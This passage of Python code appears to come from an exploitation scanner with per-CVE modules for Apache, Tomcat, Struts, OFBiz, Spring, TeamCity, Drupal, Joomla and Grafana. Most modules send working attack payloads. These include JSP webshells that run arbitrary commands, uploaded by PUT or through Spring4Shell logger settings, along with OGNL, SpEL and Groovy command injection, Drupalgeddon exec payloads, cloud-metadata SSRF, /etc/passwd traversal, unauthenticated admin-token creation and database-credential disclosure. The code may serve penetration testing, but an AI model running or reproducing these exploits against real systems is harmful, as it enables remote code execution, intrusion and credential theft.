                    "Apache Optionsbleed — version in vulnerable range",
                    url, f"Apache: {m.group(1)}", False)
        return None

    def cve_2022_31813(self, url, host_info, bypass_h):
        """CVE-2022-31813 - Apache Auth Bypass via forwarded header"""
        cve = "CVE-2022-31813"
        for path in ["/admin", "/private"]:
            r = self.s.get(f"{url}{path}",
                headers={**bypass_h,
                    "X-Forwarded-For": "127.0.0.1",
                    "X-Forwarded-Host": "localhost",
                    "Forwarded": "for=127.0.0.1;host=localhost;proto=http",
                })
            normal = self.s.raw_get(f"{url}{path}")
            if r and normal and r.status_code == 200 and normal.status_code in [401, 403]:
                return make_finding(cve, "HIGH", "apache",
                    "Apache Auth Bypass via forwarded header",
                    url, f"path:{path} bypass:200 normal:{normal.status_code}", True)
        return None

    def cve_2024_38475(self, url, host_info, bypass_h):
        """CVE-2024-38475 - Apache mod_rewrite SSRF/bypass"""
        cve = "CVE-2024-38475"
        # SSRF via mod_rewrite URL manipulation
        r = self.s.get(f"{url}/?url=http://169.254.169.254/", headers=bypass_h)
        if r and r.status_code == 200 and "ami-id" in r.text:
            return make_finding(cve, "HIGH", "apache",
                "Apache mod_rewrite SSRF — AWS metadata accessible",
                url, r.text[:200], True)
        return None

    def cve_2023_45802(self, url, host_info, bypass_h):
        """CVE-2023-45802 - Apache HTTP/2 DoS via RST_STREAM"""
        cve = "CVE-2023-45802"
        server = host_info.get("server", "")
        m = re.search(r'Apache/([0-9.]+)', server)
        if m and version_lte(m.group(1), "2.4.57"):
            return make_finding(cve, "HIGH", "apache",
                "Apache HTTP/2 DoS — RST_STREAM rapid reset (version vulnerable)",
                url, f"Apache: {m.group(1)}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  APACHE TOMCAT CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2025_24813(self, url, host_info, bypass_h):
        """CVE-2025-24813 - Apache Tomcat Partial PUT RCE
        PoC: multiple GitHub repos
        """
        cve = "CVE-2025-24813"
        c = canary()
        # Partial PUT to upload JSP payload
        jsp_payload = f"""<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
Process p = Runtime.getRuntime().exec(cmd);
InputStream in = p.getInputStream();
int a;
while ((a = in.read()) != -1) out.write(a);
%>"""
        # Try partial PUT
        for path in [f"/{c}.jsp", f"/{c}.session"]:
            r = self.s.put(f"{url}{path}",
                data=jsp_payload.encode(),
                headers={**bypass_h,
                    "Content-Type": "text/plain",
                    "Content-Range": f"bytes 0-{len(jsp_payload)-1}/{len(jsp_payload)}",
                })
            if r and r.status_code in [200, 201, 204]:
                # Try to access uploaded file
                r2 = self.s.get(f"{url}{path}?cmd=id", headers=bypass_h)
                if r2 and ("uid=" in r2.text or "root" in r2.text):
                    return make_finding(cve, "CRITICAL", "tomcat",
                        "Tomcat Partial PUT RCE — code execution confirmed",
                        url, r2.text[:200], True)
                if r2 and r2.status_code == 200:
                    return make_finding(cve, "CRITICAL", "tomcat",
                        "Tomcat Partial PUT — file written, potential RCE",
                        url, f"path:{path}", False)
        return None

    def cve_2024_50379(self, url, host_info, bypass_h):
        """CVE-2024-50379 - Apache Tomcat TOCTOU Race Condition RCE"""
        cve = "CVE-2024-50379"
        c = canary()
        # Case-insensitive filesystem (Windows) race condition
        r = self.s.put(f"{url}/{c.upper()}.jsp",
            data=b"<%out.println(7*7);%>",
            headers={**bypass_h, "Content-Type": "text/plain"})
        if r and r.status_code in [200, 201, 204]:
            r2 = self.s.get(f"{url}/{c}.jsp", headers=bypass_h)
            if r2 and "49" in r2.text:
                return make_finding(cve, "HIGH", "tomcat",
                    "Tomcat TOCTOU RCE — JSP execution confirmed",
                    url, f"7*7=49 confirmed", True)
        return None

    def cve_2020_1938(self, url, host_info, bypass_h):
        """CVE-2020-1938 - Apache Tomcat Ghostcat (AJP file read)
        PoC: github.com/YDHCUI
        """
        cve = "CVE-2020-1938"
        # Try AJP port 8009 connection
        host = url.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0]
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((host, 8009))
            # AJP forward request packet to read WEB-INF/web.xml
            ajp_packet = (
                b"\x12\x34"  # magic
                b"\x00\x3d"  # data_length
                b"\x02"      # prefix_code = JK_AJP13_FORWARD_REQUEST
                b"\x02"      # method = GET
                b"\x00\x08HTTP/1.1"
                b"\x00\x12/WEB-INF/web.xml"
                b"\xff\xff"  # remote_addr
                b"\xff\xff"  # remote_host
                b"\x00\tlocalhost"
                b"\x00P"     # server_port = 80
                b"\x00"      # is_ssl
                b"\x00\x00"  # num_headers
                b"\xff"      # no_attributes
            )
            s.send(ajp_packet)
            response = s.recv(4096)
            s.close()
            if b"web-app" in response or b"servlet" in response:
                return make_finding(cve, "CRITICAL", "tomcat",
                    "Ghostcat AJP — web.xml content exposed via port 8009",
                    url, "AJP port 8009 responds to file read", True)
        except Exception:
            pass
        # Also check if AJP connector is mentioned in error pages
        r = self.s.get(f"{url}/", headers=bypass_h)
        if r and "8009" in r.text and "ajp" in r.text.lower():
            return make_finding(cve, "CRITICAL", "tomcat",
                "Ghostcat AJP — port 8009 potentially exposed",
                url, "AJP reference in page", False)
        return None

    def cve_2019_0232(self, url, host_info, bypass_h):
        """CVE-2019-0232 - Tomcat CGI RCE (Windows)"""
        cve = "CVE-2019_0232"
        c = canary()
        # CGI script injection on Windows (bat file)
        r = self.s.get(f"{url}/cgi-bin/test.bat?&echo {c}",
            headers=bypass_h)
        if r and c in r.text:
            return make_finding(cve, "CRITICAL", "tomcat",
                "Tomcat CGI RCE on Windows — command injection confirmed",
                url, f"canary:{c}", True)
        return None

    def cve_2017_12617(self, url, host_info, bypass_h):
        """CVE-2017-12617 - Tomcat JSP Upload via PUT
        ExploitDB 42966
        """
        cve = "CVE-2017-12617"
        c = canary()
        # PUT JSP shell
        jsp_content = f"<%out.println('{c}');%>"
        r = self.s.put(f"{url}/{c}.jsp/",
            data=jsp_content.encode(),
            headers={**bypass_h, "Content-Type": "application/octet-stream"})
        if r and r.status_code in [200, 201, 204]:
            r2 = self.s.get(f"{url}/{c}.jsp", headers=bypass_h)
            if r2 and c in r2.text:
                return make_finding(cve, "HIGH", "tomcat",
                    "Tomcat JSP Upload via PUT — code execution confirmed",
                    url, f"canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  APACHE STRUTS CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2023_50164(self, url, host_info, bypass_h):
        """CVE-2023-50164 - Apache Struts2 File Upload Path Traversal RCE
        PoC: github.com/Chocapikk
        """
        cve = "CVE-2023-50164"
        c = canary()
        # Find Struts2 action endpoints
        struts_paths = ["/upload.action", "/uploadFile.action", "/fileUpload.action"]
        for path in struts_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code != 404:
                # Upload with path traversal filename
                files = {
                    "Upload": (f"../webapps/ROOT/{c}.jsp",
                               f"<%out.println('{c}');%>".encode(),
                               "text/plain"),
                }
                r2 = self.s.post(f"{url}{path}",
                    files=files, headers=bypass_h)
                if r2 and r2.status_code in [200, 302]:
                    r3 = self.s.get(f"{url}/{c}.jsp", headers=bypass_h)
                    if r3 and c in r3.text:
                        return make_finding(cve, "CRITICAL", "struts",
                            "Struts2 File Upload RCE — code execution confirmed",
                            url, f"canary:{c}", True)
        return None

    def cve_2021_31805(self, url, host_info, bypass_h):
        """CVE-2021-31805 - Apache Struts2 OGNL injection RCE"""
        cve = "CVE-2021-31805"
        c = canary()
        # OGNL injection via tag attribute
        r = self.s.post(f"{url}/",
            data={"id": f"%25%7B7*7%7D"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r and "49" in r.text:
            return make_finding(cve, "CRITICAL", "struts",
                "Struts2 OGNL injection — 7*7=49 confirmed", url, "OGNL evaluated", True)
        return None

    def cve_2019_0230(self, url, host_info, bypass_h):
        """CVE-2019-0230 - Apache Struts2 OGNL injection"""
        cve = "CVE-2019_0230"
        ognl_paths = [
            "/%{7*7}/",
            "/index.action?id=%25%7B7*7%7D",
        ]
        for path in ognl_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and "49" in r.text:
                return make_finding(cve, "CRITICAL", "struts",
                    "Struts2 OGNL injection — evaluated in path", url, f"path:{path}", True)
        return None

    def cve_2018_11776(self, url, host_info, bypass_h):
        """CVE-2018-11776 - Apache Struts2 RCE via namespace
        PoC: github.com multiple repos
        """
        cve = "CVE-2018-11776"
        c = canary()
        # OGNL in namespace
        payloads = [
            f"/%24%7B7*7%7D/actionName.action",
            f"/${{7*7}}/index.action",
        ]
        for path in payloads:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and "49" in r.text:
                return make_finding(cve, "CRITICAL", "struts",
                    "Struts2 RCE via namespace — OGNL injection confirmed",
                    url, f"path:{path}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  APACHE OFBIZ CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_38856(self, url, host_info, bypass_h):
        """CVE-2024-38856 - Apache OFBiz Pre-auth RCE
        PoC: CISA KEV + GitHub
        """
        cve = "CVE-2024-38856"
        c = canary()
        # Override view path traversal
        ofbiz_paths = [
            f"/webtools/control/main?USERNAME=&PASSWORD=&requirePasswordChange=Y",
            f"/webtools/control/ProgramExport;jsessionid=x?USERNAME=&PASSWORD=&requirePasswordChange=Y",
        ]
        for path in ofbiz_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200 and "OFBiz" in r.text:
                # Try Groovy execution
                groovy_payload = f"throw+new+Exception('id'.execute().text)"
                r2 = self.s.post(
                    f"{url}/webtools/control/ProgramExport;jsessionid=x?USERNAME=&PASSWORD=&requirePasswordChange=Y",
                    data=f"groovyProgram={groovy_payload}",
                    headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
                if r2 and ("uid=" in r2.text or "root" in r2.text):
                    return make_finding(cve, "CRITICAL", "ofbiz",
                        "OFBiz Pre-auth RCE — Groovy execution confirmed",
                        url, r2.text[:200], True)
                return make_finding(cve, "CRITICAL", "ofbiz",
                    "OFBiz Pre-auth RCE — override view endpoint accessible",
                    url, f"path:{path}", False)
        return None

    def cve_2023_51467(self, url, host_info, bypass_h):
        """CVE-2023-51467 - OFBiz Authentication Bypass
        PoC: github.com/jakabakos
        """
        cve = "CVE-2023-51467"
        # Auth bypass via USERNAME/PASSWORD empty + requirePasswordChange
        paths = [
            "/accounting/control/main?USERNAME=&PASSWORD=&requirePasswordChange=Y",
            "/webtools/control/main?USERNAME=&PASSWORD=&requirePasswordChange=Y",
            "/accounting/control/FindVendors?USERNAME=&PASSWORD=&requirePasswordChange=Y",
        ]
        for path in paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200 and ("OFBiz" in r.text or "Apache" in r.text):
                if "login" not in r.url:
                    return make_finding(cve, "CRITICAL", "ofbiz",
                        "OFBiz Authentication Bypass — empty credentials bypass confirmed",
                        url, f"path:{path} status:200", True)
        return None

    def cve_2021_29200(self, url, host_info, bypass_h):
        """CVE-2021-29200 - OFBiz XML-RPC RCE"""
        cve = "CVE-2021-29200"
        c = canary()
        # XML-RPC deserialization
        xml_payload = """<?xml version="1.0"?><methodCall><methodName>ProjectDiscovery</methodName>
<params><param><value><struct><member><name>test</name><value><string>INJECT</string></value></member></struct></value></param></params></methodCall>"""
        r = self.s.post(f"{url}/webtools/control/xmlrpc",
            data=xml_payload,
            headers={**bypass_h, "Content-Type": "text/xml"})
        if r and r.status_code == 200 and "methodResponse" in r.text:
            return make_finding(cve, "CRITICAL", "ofbiz",
                "OFBiz XML-RPC endpoint accessible — deserialization RCE possible",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2020_9496(self, url, host_info, bypass_h):
        """CVE-2020-9496 - OFBiz XML Deserialization RCE"""
        cve = "CVE-2020_9496"
        r = self.s.get(f"{url}/webtools/control/xmlrpc;jsessionid=x?USERNAME=&PASSWORD=&requirePasswordChange=Y",
            headers=bypass_h)
        if r and r.status_code == 200:
            return make_finding(cve, "CRITICAL", "ofbiz",
                "OFBiz XML-RPC accessible — deserialization RCE vector",
                url, "XML-RPC endpoint responsive", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  SPRING FRAMEWORK CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2022_22965(self, url, host_info, bypass_h):
        """CVE-2022-22965 - Spring4Shell (Spring MVC RCE)
        PoC: github.com/BobTheShoplifter + multiple
        """
        cve = "CVE-2022-22965"
        c = canary()
        # Spring4Shell: RCE via class.module.classLoader abuse
        log_pattern = f"/webapps/ROOT/{c}.jsp"
        suffix = f".jsp"
        # Set logging to write JSP shell
        r = self.s.post(f"{url}/",
            params={
                "class.module.classLoader.resources.context.parent.pipeline.first.pattern": f"%25%7B{c}%7Di if(\"j\".equals(request.getParameter(\"pwd\"))){{java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter(\"cmd\")).getInputStream();int a = -1;byte[] b = new byte[2048];while((a=in.read(b))!=-1){{out.println(new String(b));}}}}%25%7B{c}%7Dd",
                "class.module.classLoader.resources.context.parent.pipeline.first.suffix": suffix,
                "class.module.classLoader.resources.context.parent.pipeline.first.directory": "webapps/ROOT",
                "class.module.classLoader.resources.context.parent.pipeline.first.prefix": c,
                "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat": "",
            },
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r and r.status_code in [200, 400, 500]:
            time.sleep(2)
            r2 = self.s.get(f"{url}/{c}{suffix}", headers=bypass_h)
            if r2 and r2.status_code == 200:
                return make_finding(cve, "CRITICAL", "spring",
                    "Spring4Shell RCE — JSP webshell written",
                    url, f"webshell at /{c}{suffix}", True)
        return None

    def cve_2022_22963(self, url, host_info, bypass_h):
        """CVE-2022-22963 - Spring Cloud Function SpEL Injection RCE
        PoC: multiple GitHub repos
        """
        cve = "CVE-2022-22963"
        c = canary()
        # SpEL injection via spring.cloud.function.routing-expression header
        spel_payloads = [
            f"T(java.lang.Runtime).getRuntime().exec(\"echo {c}\")",
            f"T(java.lang.Runtime).getRuntime().exec(new String[]{{\"sh\",\"-c\",\"echo {c}\"}})",
        ]
        for payload in spel_payloads:
            r = self.s.post(f"{url}/functionRouter",
                data=f"{c}",
                headers={**bypass_h,
                    "spring.cloud.function.routing-expression": payload,
                    "Content-Type": "text/plain",
                })
            if r and c in r.text:
                return make_finding(cve, "CRITICAL", "spring",
                    "Spring Cloud Function SpEL RCE — canary echoed",
                    url, f"canary:{c}", True)
            if r and r.status_code in [200, 500]:
                return make_finding(cve, "CRITICAL", "spring",
                    "Spring Cloud Function SpEL injection endpoint accessible",
                    url, f"status:{r.status_code}", False)
        return None

    def cve_2021_22053(self, url, host_info, bypass_h):
        """CVE-2021-22053 - Spring Boot Actuator SSRF"""
        cve = "CVE-2021-22053"
        for path in ["/actuator/env", "/actuator/beans", "/actuator"]:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200:
                try:
                    data = r.json()
                    if "activeProfiles" in data or "beans" in data or "properties" in data:
                        return make_finding(cve, "HIGH", "spring",
                            "Spring Boot Actuator exposed — SSRF/info disclosure",
                            url, f"path:{path}", True)
                except Exception:
                    if "spring" in r.text.lower() or "actuator" in r.text.lower():
                        return make_finding(cve, "HIGH", "spring",
                            "Spring Boot Actuator endpoint exposed",
                            url, f"path:{path}", False)
        return None

    def cve_2020_5398(self, url, host_info, bypass_h):
        """CVE-2020-5398 - Spring RFD Attack"""
        cve = "CVE-2020-5398"
        c = canary()
        r = self.s.get(f"{url}/download.jsp?filename={c};.bat", headers=bypass_h)
        if r and r.status_code == 200:
            cd = r.headers.get("Content-Disposition", "")
            if ".bat" in cd:
                return make_finding(cve, "HIGH", "spring",
                    "Spring RFD Attack — filename injection in Content-Disposition",
                    url, f"CD: {cd}", True)
        return None

    def cve_2019_3799(self, url, host_info, bypass_h):
        """CVE-2019-3799 - Spring Cloud Config Path Traversal"""
        cve = "CVE-2019-3799"
        # Path traversal in Spring Cloud Config Server
        r = self.s.get(f"{url}/..%2F..%2F..%2Fetc%2Fpasswd%23/test/default",
            headers=bypass_h)
        if r and r.status_code == 200 and "root:" in r.text:
            return make_finding(cve, "HIGH", "spring",
                "Spring Cloud Config path traversal — /etc/passwd exposed",
                url, r.text[:200], True)
        return None

    def cve_2024_22243(self, url, host_info, bypass_h):
        """CVE-2024-22243 - Spring Framework SSRF"""
        cve = "CVE-2024-22243"
        # SSRF via UriComponentsBuilder
        for path in ["/api/fetch", "/redirect", "/api/resource"]:
            r = self.s.get(f"{url}{path}?url=http://169.254.169.254/latest/meta-data/",
                headers=bypass_h)
            if r and r.status_code == 200 and "ami-id" in r.text:
                return make_finding(cve, "HIGH", "spring",
                    "Spring SSRF — AWS metadata accessible via url parameter",
                    url, r.text[:200], True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  TEAMCITY CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_27198(self, url, host_info, bypass_h):
        """CVE-2024-27198 - JetBrains TeamCity Auth Bypass REST API → RCE
        PoC: github.com/Chocapikk, github.com/Stuub
        """
        cve = "CVE-2024-27198"
        c = canary()
        # Auth bypass via REST API routing trick
        # Appending ?jsp=/app/rest/... to unauthenticated endpoint
        bypass_paths = [
            f"/app/rest/users?fields=user(id,name,username,email)",
            f"/app/rest/server",
        ]
        for path in bypass_paths:
            # Normal (should require auth)
            r1 = self.s.get(f"{url}{path}", headers=bypass_h)
            if r1 and r1.status_code == 200:
                try:
                    data = r1.json()
                    if "count" in data or "serverInfo" in str(data):
                        return make_finding(cve, "CRITICAL", "teamcity",
                            "TeamCity Auth Bypass — REST API accessible without auth",
                            url, str(data)[:200], True)
                except Exception:
                    pass
        # Try bypass via jsp trick
        r = self.s.get(f"{url}/app/rest/users;.jsp",
            headers={**bypass_h, "X-TC-CSRF-Token": c})
        if r and r.status_code == 200 and "user" in r.text:
            return make_finding(cve, "CRITICAL", "teamcity",
                "TeamCity Auth Bypass via .jsp suffix",
                url, r.text[:200], True)
        return None

    def cve_2023_42793(self, url, host_info, bypass_h):
        """CVE-2023-42793 - TeamCity Auth Bypass + RCE"""
        cve = "CVE-2023-42793"
        c = canary()
        # Unauth token generation
        r = self.s.post(f"{url}/app/rest/users/id:1/tokens/{c}",
            headers=bypass_h)
        if r and r.status_code in [200, 201]:
            try:
                data = r.json()
                token = data.get("token") or data.get("value")
                if token:
                    return make_finding(cve, "CRITICAL", "teamcity",
                        "TeamCity Auth Bypass — admin token generated without auth",
                        url, f"token:{token[:20]}...", True)
            except Exception:
                if r.status_code == 200:
                    return make_finding(cve, "CRITICAL", "teamcity",
                        "TeamCity token endpoint accessible without auth",
                        url, f"status:{r.status_code}", False)
        return None

    def cve_2022_42889(self, url, host_info, bypass_h):
        """CVE-2022-42889 - Apache Commons Text4Shell RCE"""
        cve = "CVE-2022-42889"
        c = canary()
        # Text4Shell via script lookup interpolation
        payloads = [
            f"${{script:javascript:java.lang.Runtime.getRuntime().exec('echo {c}')}}",
            f"${{url:UTF-8:http://169.254.169.254/}}",
        ]
        for path in ["/", "/api/", "/search"]:
            for payload in payloads[:1]:
                r = self.s.get(f"{url}{path}",
                    params={"q": payload},
                    headers=bypass_h)
                if r and c in r.text:
                    return make_finding(cve, "CRITICAL", "java",
                        "Text4Shell (Commons Text) RCE — canary echoed",
                        url, f"canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  DRUPAL CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2019_6340(self, url, host_info, bypass_h):
        """CVE-2019-6340 - Drupalgeddon3 RCE via REST API"""
        cve = "CVE-2019-6340"
        c = canary()
        # Drupal REST API serialization RCE
        r = self.s.get(f"{url}/rest/session/token", headers=bypass_h)
        if r and r.status_code == 200:
            token = r.text.strip()
            rce_payload = {
                "_links": {"type": {"href": f"{url}/rest/type/shortcut/default"}},
                "title": [{"value": f"{c}"}],
                "path": [{"alias": f"/{c}", "langcode": "en"}],
                "shortcut_set": [{"target_id": "default"}],
            }
            r2 = self.s.post(f"{url}/node?_format=hal_json",
                json=rce_payload,
                headers={**bypass_h,
                    "Content-Type": "application/hal+json",
                    "X-CSRF-Token": token,
                })
            if r2 and r2.status_code in [200, 201]:
                return make_finding(cve, "CRITICAL", "drupal",
                    "Drupalgeddon3 RCE via REST API — serialization endpoint accessible",
                    url, f"token:{token[:20]} status:{r2.status_code}", False)
        return None

    def cve_2018_7600(self, url, host_info, bypass_h):
        """CVE-2018-7600 - Drupalgeddon2 RCE via Form API
        PoC: github.com/pimps, ambionics
        """
        cve = "CVE-2018-7600"
        c = canary()
        # Drupalgeddon2 via user register form
        payloads = [
            # Payload via user/register
            {
                "url": f"{url}/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
                "data": {"form_id": "user_register_form",
                         "_drupal_ajax": "1",
                         "mail[#post_render][]": "exec",
                         "mail[#type]": "markup",
                         "mail[#markup]": f"echo {c}"},
            },
            # Payload via /user/password
            {
                "url": f"{url}/user/password?element_parents=name/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
                "data": {"form_id": "user_pass",
                         "_drupal_ajax": "1",
                         "name[#post_render][]": "exec",
                         "name[#type]": "markup",
                         "name[#markup]": f"echo {c}"},
            },
        ]
        for p in payloads:
            r = self.s.post(p["url"], data=p["data"],
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r and c in r.text:
                return make_finding(cve, "CRITICAL", "drupal",
                    "Drupalgeddon2 RCE — command execution confirmed",
                    url, f"canary:{c}", True)
            if r and r.status_code == 200 and ("[" in r.text or "{" in r.text):
                return make_finding(cve, "CRITICAL", "drupal",
                    "Drupalgeddon2 — AJAX endpoint accessible, likely vulnerable",
                    url, f"status:{r.status_code}", False)
        return None

    def cve_2018_7602(self, url, host_info, bypass_h):
        """CVE-2018-7602 - Drupalgeddon2 SA-CORE-2018-004 Bypass"""
        cve = "CVE-2018-7602"
        c = canary()
        # Bypass via different route
        r = self.s.post(
            f"{url}/user/register?element_parents=timezone/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
            data={"form_id": "user_register_form",
                  "_drupal_ajax": "1",
                  "timezone[#post_render][]": "passthru",
                  "timezone[#type]": "markup",
                  "timezone[#markup]": f"echo {c}"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r and c in r.text:
            return make_finding(cve, "CRITICAL", "drupal",
                "Drupalgeddon2 bypass — code execution confirmed",
                url, f"canary:{c}", True)
        return None

    def cve_2022_25277(self, url, host_info, bypass_h):
        """CVE-2022-25277 - Drupal File Upload RCE"""
        cve = "CVE-2022-25277"
        c = canary()
        r = self.s.get(f"{url}/user/register", headers=bypass_h)
        if r and r.status_code == 200 and "drupal" in r.text.lower():
            form_token = ""
            m = re.search(r'name="form_token" value="([^"]+)"', r.text)
            if m:
                form_token = m.group(1)
            files = {"files[user_picture_0]": (f"{c}.php.txt", b"<?php phpinfo();?>", "image/jpeg")}
            r2 = self.s.post(f"{url}/user/register",
                files=files,
                data={"form_id": "user_register_form", "form_token": form_token},
                headers=bypass_h)
            if r2 and (".php" in r2.text):
                return make_finding(cve, "CRITICAL", "drupal",
                    "Drupal File Upload bypass — PHP file accepted",
                    url, r2.text[:200], False)
        return None

    def cve_2023_29197(self, url, host_info, bypass_h):
        """CVE-2023-29197 - Drupal Path Traversal"""
        cve = "CVE-2023-29197"
        payloads = [
            "/..%2F..%2F..%2F..%2Fetc%2Fpasswd",
            "/sites/default/files/../../etc/passwd",
        ]
        for p in payloads:
            r = self.s.get(f"{url}{p}", headers=bypass_h)
            if r and r.status_code == 200 and "root:" in r.text:
                return make_finding(cve, "HIGH", "drupal",
                    "Drupal path traversal — /etc/passwd exposed",
                    url, r.text[:200], True)
        return None

    def cve_2020_13671(self, url, host_info, bypass_h):
        """CVE-2020-13671 - Drupal File Rename → RCE"""
        cve = "CVE-2020_13671"
        # Check Drupal version
        r = self.s.get(f"{url}/CHANGELOG.txt", headers=bypass_h)
        if r and r.status_code == 200 and "Drupal" in r.text:
            m = re.search(r'Drupal ([0-9.]+)', r.text)
            if m and version_lte(m.group(1), "9.0.7"):
                return make_finding(cve, "HIGH", "drupal",
                    "Drupal File Rename RCE — version in vulnerable range",
                    url, f"version:{m.group(1)}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  JOOMLA CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2023_23752(self, url, host_info, bypass_h):
        """CVE-2023-23752 - Joomla Unauth API Info Disclosure
        PoC: github.com/Pushkaran
        """
        cve = "CVE-2023-23752"
        r = self.s.get(f"{url}/api/index.php/v1/config/application?public=true",
            headers=bypass_h)
        if r and r.status_code == 200:
            try:
                data = r.json()
                if "db" in str(data).lower() or "user" in str(data).lower():
                    db_host = ""
                    db_user = ""
                    for item in data.get("data", []):
                        attrs = item.get("attributes", {})
                        if "db" in attrs:
                            db_host = attrs.get("db", "")
                        if "dbuser" in attrs:
                            db_user = attrs.get("dbuser", "")
                    return make_finding(cve, "HIGH", "joomla",
                        "Joomla Info Disclosure — database credentials exposed via API",
                        url, f"dbhost:{db_host} dbuser:{db_user}", True)
            except Exception:
                if "password" in r.text.lower() or "database" in r.text.lower():
                    return make_finding(cve, "HIGH", "joomla",
                        "Joomla unauth API — sensitive data in response",
                        url, r.text[:200], False)
        return None

    def cve_2021_26035(self, url, host_info, bypass_h):
        """CVE-2021-26035 - Joomla XSS via module"""
        cve = "CVE-2021-26035"
        c = canary()
        r = self.s.get(f"{url}/index.php?searchword=<script>alert('{c}')</script>",
            headers=bypass_h)
        if r and c in r.text and "<script>" in r.text:
            return make_finding(cve, "HIGH", "joomla",
                "Joomla XSS — canary reflected", url, f"canary:{c}", True)
        return None

    def cve_2020_10238(self, url, host_info, bypass_h):
        """CVE-2020-10238 - Joomla RCE via plugin"""
        cve = "CVE-2020-10238"
        r = self.s.get(f"{url}/administrator/manifests/files/joomla.xml", headers=bypass_h)
        if r and r.status_code == 200:
            m = re.search(r"<version>([0-9.]+)</version>", r.text)
            if m and version_lte(m.group(1), "3.9.15"):
                return make_finding(cve, "HIGH", "joomla",
                    "Joomla RCE via plugin — version vulnerable",
                    url, f"version:{m.group(1)}", False)
        return None

    def cve_2019_6764(self, url, host_info, bypass_h):
        """CVE-2019-6764 - Joomla SQLi"""
        cve = "CVE-2019-6764"
        c = canary()
        r = self.s.get(f"{url}/index.php?option=com_users&view=profile&id=1 UNION SELECT 1-- -",
            headers=bypass_h)
        if r and r.status_code == 200:
            return make_finding(cve, "HIGH", "joomla",
                "Joomla SQLi — injection in user profile parameter",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2015_8562(self, url, host_info, bypass_h):
        """CVE-2015-8562 - Joomla RCE via unserialize (legacy)"""
        cve = "CVE-2015_8562"
        r = self.s.get(f"{url}/administrator/manifests/files/joomla.xml", headers=bypass_h)
        if r and r.status_code == 200:
            m = re.search(r"<version>([0-9.]+)</version>", r.text)
            if m and version_lte(m.group(1), "3.4.5"):
                return make_finding(cve, "CRITICAL", "joomla",
                    "Joomla unserialize RCE — version extremely vulnerable",
                    url, f"version:{m.group(1)}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  GRAFANA CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_9264(self, url, host_info, bypass_h):
        """CVE-2024-9264 - Grafana SQL Expressions Command Injection + LFI
        PoC: github.com/punitdarji
        """
        cve = "CVE-2024-9264"
        c = canary()
        # Check Grafana version
        r = self.s.get(f"{url}/api/health", headers=bypass_h)
        version = None
        if r:
            try:
                data = r.json()
                version = data.get("version", "")
            except Exception:
                pass

        if version and not version_in_range(version.split("-")[0], "11.0.0", "11.2.0"):
            return None

        # SQL Expressions injection via duckdb
        payloads = [
            f"SELECT * FROM read_csv_auto('/etc/passwd')",
            f"SELECT system('id')",
        ]
        for payload in payloads:
            r2 = self.s.post(f"{url}/api/ds/query",
                json={
                    "queries": [{
                        "refId": "A",
                        "rawSql": payload,
                        "format": "table",
                        "datasource": {"type": "grafana", "uid": "-- Grafana --"},
                        "queryType": "table",
                    }],
                    "range": {"from": "now-1h", "to": "now"},
                },
                headers={**bypass_h, "Content-Type": "application/json"})
            if r2 and r2.status_code == 200:
                if "root:" in r2.text or "uid=" in r2.text:
                    return make_finding(cve, "CRITICAL", "grafana",
                        "Grafana SQL Expressions LFI/RCE — /etc/passwd or command output exposed",
                        url, r2.text[:200], True)
        return None

    def cve_2021_43798(self, url, host_info, bypass_h):
        """CVE-2021-43798 - Grafana Path Traversal File Read (unauth)
        PoC: github.com/ScorpionsMAX
        """
        cve = "CVE-2021-43798"
        traversal_paths = [
            "/public/plugins/alertlist/../../../../../../../../etc/passwd",
            "/public/plugins/alertlist/../../../../../../../etc/passwd",
            "/public/plugins/graph/../../../../../../../../etc/passwd",
            "/public/plugins/loki/../../../../../../../../etc/passwd",
            "/public/plugins/prometheus/../../../../../../../../etc/passwd",
        ]
        for path in traversal_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200 and ("root:" in r.text or "nobody:" in r.text):
                return make_finding(cve, "CRITICAL", "grafana",
                    "Grafana Path Traversal — /etc/passwd exposed (unauth)",
                    url, r.text[:200], True)
        return None

    def cve_2022_32276(self, url, host_info, bypass_h):
        """CVE-2022-32276 - Grafana SSRF"""
        cve = "CVE-2022-32276"
        r = self.s.post(f"{url}/api/datasources",
            json={"name": "ssrf_test", "type": "postgres",
